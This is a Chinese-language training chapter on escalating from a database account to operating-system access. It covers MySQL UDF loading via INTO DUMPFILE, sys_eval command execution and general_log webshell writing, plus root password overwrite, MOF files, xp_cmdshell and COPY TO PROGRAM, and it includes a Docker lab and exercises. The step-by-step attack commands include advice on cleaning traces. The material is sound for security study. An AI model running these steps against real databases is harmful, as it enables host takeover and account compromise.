权限提升
========================================

本节导学
----------------------------------------
学完这一节，你能在拿到一个数据库账号后，判断它能不能从"库内"跨到"系统上"：MySQL 用 UDF 或写文件，SQL Server 用 ``xp_cmdshell``，PostgreSQL 用 ``COPY ... PROGRAM``，Oracle 用 ``UTL_FILE`` 与 Java。前置知识是 ``sql/cheatsheet`` 里各库的能力分组。真实工作里，"数据库账号能不能提权"直接决定单点漏洞能不能变成主机权限。

原理
----------------------------------------
UDF（User Defined Function，用户自定义函数）是 MySQL 提供的一个功能，可以通过编写 DLL 扩展为 MySQL 添加新函数，扩充其功能。当获得 MySQL 权限之后，即可通过这种方式上传自定义的扩展文件，从 MySQL 中执行系统命令。

类比：数据库像一间只允许"内部员工"操作的控制室，正常入口只能查表。UDF 相当于你往控制室的工具箱里塞了一把自制工具，之后用普通的"调用工具"指令就能让它执行你写的动作——系统不区分这是官方工具还是你塞进去的。

因果链：注入或弱口令拿到账号 → 账号有写文件权限 → 把动态库落到 ``plugin_dir`` → ``CREATE FUNCTION`` 把库注册成函数 → 调用函数即执行库里的代码 → 代码以 mysqld 进程身份运行 → 得到系统权限。每一环都需要权限前提，缺一环就只能停在库内。

分类与判断
----------------------------------------
按"提权通道"分四类，每类一句判据：

- UDF 提权：``SELECT @@plugin_dir`` 可读，且能往该目录写文件（``FILE`` 权限 + ``secure_file_priv`` 允许）。判据是"库文件能落到 plugin 目录并被 ``CREATE FUNCTION`` 接受"。
- 写文件提权：能写 ``/etc/cron.d``、``/var/spool/cron``、计划任务目录或 Web 根。判据是"目录可写且会被系统或 Web 服务执行"。
- 改账号提权：能写 ``mysql.user`` 表或有 ``CREATE USER``/``GRANT`` 权限。判据是"改完之后 ``FLUSH PRIVILEGES`` 成功，并能以新账号登录"。
- 无 FILE 权限时的替代：``SUPER`` 改 ``general_log`` 指向可执行路径，或利用 ``sp_OACreate``、``COPY PROGRAM``、``dbms_scheduler`` 之类库内执行入口。判据是"存在以管理员身份执行的存储过程或扩展"。

前置知识速查
----------------------------------------
先确认权限，再谈提权：

::

    SELECT user(), current_user();          -- 我到底是谁
    SHOW GRANTS FOR CURRENT_USER();         -- 我有什么
    SELECT @@version, @@plugin_dir, @@secure_file_priv;

MySQL 的 UDF 注册与调用语法：

::

    CREATE FUNCTION sys_eval RETURNS STRING SONAME 'udf.so';
    SELECT sys_eval('id');
    DROP FUNCTION sys_eval;

其它库的等价入口，判断时一起看：MSSQL 的 ``EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;``，PostgreSQL 的 ``COPY (SELECT 'x') TO PROGRAM 'id';``，Oracle 的 ``dbms_scheduler.create_job`` 指定 ``external_script``。

环境准备
----------------------------------------
起一个可控的 MySQL，故意放开文件权限，用来完整走一遍 UDF：

::

    docker run -d --name mysql-lab -p PORT:3306 \
      -e MYSQL_ROOT_PASSWORD=pass mysql:5.7 --secure-file-priv=""
    docker exec -it mysql-lab mysql -uroot -ppass -e "select @@plugin_dir, @@secure_file_priv"

再建一个受限账号 ``low``（只给 ``SELECT``）对照，用它登录后重复下面的步骤，就能看清"缺 ``FILE`` 权限时哪一步会断"。

分步实操
----------------------------------------
Step 1：确认权限与目录
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：读出账号权限、插件目录、文件读写白名单。

::

    SELECT @@plugin_dir;            -- /usr/lib/mysql/plugin/
    SELECT @@secure_file_priv;      -- 空 = 不限制；有值 = 只能写该目录
    SHOW GRANTS FOR CURRENT_USER(); -- 看有没有 FILE、SUPER、INSERT on mysql.*

应看到：``plugin_dir`` 有绝对路径；``secure_file_priv`` 为空或包含 ``plugin_dir``。判读：若 ``secure_file_priv`` 指向别的目录且不等于 ``plugin_dir``，UDF 这条路基本走不通，转 Step 5 的替代通道。

Step 2：把动态库落到插件目录
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：用 ``INTO DUMPFILE`` 原样写入二进制内容。库文件本体需要提前准备好（常见的是 lib_mysqludf_sys 的编译产物）。

::

    SELECT 0x7f454c46... INTO DUMPFILE '/usr/lib/mysql/plugin/udf.so';

应看到：语句返回成功，目录里出现 ``udf.so``，大小与源文件一致。判读：报 ``Can't create file`` 是目录不可写或白名单拦截；报 ``File exists`` 是文件已存在，先删或换名。``DUMPFILE`` 不追加换行、不转义，是写二进制的唯一选择，``OUTFILE`` 会破坏二进制内容。

Step 3：注册并调用函数
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把库注册成 SQL 函数，然后调用执行命令。

::

    CREATE FUNCTION sys_eval RETURNS STRING SONAME 'udf.so';
    SELECT sys_eval('id');
    SELECT sys_exec('touch /tmp/pwned');

应看到：``CREATE FUNCTION`` 返回空；``sys_eval`` 返回命令输出（如 ``uid=999(mysql)``）。判读：报 ``Function 'sys_eval' has already been registered`` 说明之前注册过，直接调用即可；报 ``Can't open shared library`` 是架构不匹配（32 位库放到 64 位服务上）或依赖缺失。

Step 4：确认身份与清理
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：确认命令以谁的身份执行，然后清理痕迹。

::

    SELECT sys_eval('id; hostname; uname -a');
    DROP FUNCTION sys_eval;
    -- 删除文件：换个能执行命令的函数，或直接从系统侧删

应看到：``id`` 显示的是 mysqld 的运行账号，通常是 ``mysql``。判读：如果不是 root，说明提权只到服务账号，还需要本地提权链；清理时记得同时删 ``mysql.func`` 表里的记录（5.7 之前）与磁盘上的库文件。

Step 5：没有 FILE 权限时的替代路径
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：按目标数据库选一条不需要写文件的通道。

::

    -- MySQL：SUPER 改日志路径（需要 SUPER）
    SET GLOBAL general_log_file='/var/www/html/x.php';
    SET GLOBAL general_log='on';
    SELECT '<?php echo 1;?>';

    -- MySQL：能写 mysql 库时直接改口令或加账号
    UPDATE mysql.user SET authentication_string=PASSWORD('x') WHERE user='root';
    FLUSH PRIVILEGES;

    -- Windows：MOF 提权，写 %SystemRoot%\system32\wbem\mof\ 下的文件由 WMI 定时执行
    SELECT 0x... INTO DUMPFILE 'C:\\Windows\\System32\\wbem\\mof\\x.mof';

应看到：日志文件出现在 Web 根且内容可控；或改完口令后能用新口令登录。判读：``general_log`` 需要 ``SUPER``，5.7 之后该权限被拆细；MOF 只在旧版 Windows 与未打补丁的环境有效。

Step 6：版本差异
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：用 ``SELECT @@version`` 核对版本对提权路径的影响。5.5、5.7、8.0 差别很大。

应看到并记住：5.7 起 ``mysql.func`` 表被内部表共同管理，8.0 移除了 ``PASSWORD()`` 函数且默认 ``secure_file_priv`` 指向 ``/var/lib/mysql-files``；8.0 还要求 UDF 库文件的所有者与权限符合限制。判读：在 8.0 上照搬 5.5 的步骤，最常卡在 ``secure_file_priv`` 与文件属主两处。

验证与判读
----------------------------------------
成功的标志只有一个：命令输出回来，且 ``id`` 显示的身份明确。只是"文件写成功"不算提权完成，文件能不能被执行取决于路径与系统配置。

失败时先查三件事：``secure_file_priv`` 是否允许目标目录；``plugin_dir`` 是否真的可写（看目录属主）；库文件架构是否与服务端一致。

常见坑
----------------------------------------
- 用 ``OUTFILE`` 写二进制：会被转义并追加换行，库文件损坏，必须用 ``DUMPFILE``。
- 忘记 ``secure_file_priv``：默认配置下只能写一个受限目录，写到别处一律失败。
- 直接 ``CREATE FUNCTION`` 却没放库文件：报 ``Can't open shared library``，被误判成权限不足。
- 32 位与 64 位混用：报错信息很含糊，实际是架构不匹配。
- 提权成功后不清理：``mysql.func`` 记录与磁盘文件都会留下痕迹，影响后续复现。

练习
----------------------------------------
1. 在容器里给账号加 ``FILE`` 权限，完整走一遍 Step 2 到 Step 4。
2. 把 ``secure_file_priv`` 指向一个非插件目录，验证 UDF 在哪一步失败，写出判据。
3. 用 ``general_log`` 写一个 Web 文件，说明为什么它不需要 ``FILE`` 权限。
4. 综合题：目标 MySQL 8.0，只有 ``SELECT`` 与 ``INSERT`` 权限，``secure_file_priv`` 已设，写出仍可尝试的两条路径并说明前提。

小结
----------------------------------------
提权的本质是把"库内执行"换成"系统执行"。先看 ``FILE``/``SUPER`` 与 ``secure_file_priv``，再决定走 UDF、写文件还是改账号；每一步都要有一个可观测的成功标志。

参考链接
----------------------------------------
- `MySQL: 添加函数 <https://dev.mysql.com/doc/refman/8.0/en/create-function-udf.html>`_
- `MySQL: secure_file_priv <https://dev.mysql.com/doc/refman/8.0/en/server-system-variables.html>`_
- `PayloadsAllTheThings: MySQL Injection <https://github.com/swisskyrepo/PayloadsAllTheThings>`_